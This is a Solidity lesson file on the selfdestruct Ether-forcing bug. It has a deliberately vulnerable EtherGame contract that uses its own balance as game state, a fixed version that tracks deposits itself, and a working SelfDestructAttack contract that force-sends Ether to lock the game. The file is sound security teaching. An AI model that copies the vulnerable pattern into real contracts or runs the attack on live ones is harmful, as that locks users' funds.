// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

/**
 * @title Lesson 03 - Forcing Ether with selfdestruct
 * @notice Adapted from Solidity by Example (https://solidity-by-example.org/hacks/self-destruct/), MIT.
 *
 * WARNING: EtherGame is INTENTIONALLY VULNERABLE. Do not deploy it.
 *
 * BACKGROUND
 *   A contract cannot refuse Ether sent by `selfdestruct(target)`: no code on
 *   the target runs. (After the Cancun upgrade, EIP-6780, selfdestruct no longer
 *   deletes the contract unless it was created in the same transaction - but it
 *   STILL force-sends the whole balance.) Ether can also arrive as a block reward.
 *
 * THE BUG
 *   EtherGame uses `address(this).balance` as its game state.
 *
 * THE ATTACK
 *   Push the balance past the 7 ETH target with selfdestruct. Nobody can
 *   deposit again, nobody becomes winner, and the Ether is locked forever.
 *
 * THE FIX (EtherGameFixed)
 *   Never rely on `address(this).balance` for logic. Track deposits yourself.
 */

contract EtherGame {
    uint256 public constant TARGET_AMOUNT = 7 ether;
    address public winner;

    function deposit() public payable {
        require(msg.value == 1 ether, "You can only send 1 Ether");

        uint256 balance = address(this).balance; // BUG: attacker can inflate this
        require(balance <= TARGET_AMOUNT, "Game is over");

        if (balance == TARGET_AMOUNT) {
            winner = msg.sender;
        }
    }

    function claimReward() public {
        require(msg.sender == winner, "Not winner");
        (bool sent,) = msg.sender.call{value: address(this).balance}("");
        require(sent, "Failed to send Ether");
    }
}

contract EtherGameFixed {
    uint256 public constant TARGET_AMOUNT = 7 ether;
    uint256 public balance; // internal accounting - cannot be force-fed
    address public winner;

    function deposit() public payable {
        require(msg.value == 1 ether, "You can only send 1 Ether");

        balance += msg.value;
        require(balance <= TARGET_AMOUNT, "Game is over");

        if (balance == TARGET_AMOUNT) {
            winner = msg.sender;
        }
    }

    function claimReward() public {
        require(msg.sender == winner, "Not winner");
        uint256 amount = balance;
        balance = 0;
        (bool sent,) = msg.sender.call{value: amount}("");
        require(sent, "Failed to send Ether");
    }
}

contract SelfDestructAttack {
    address public immutable game;

    constructor(address _game) {
        game = _game;
    }

    function attack() public payable {
        // Force-send all Ether to the game. The game's code does not run.
        selfdestruct(payable(game));
    }
}
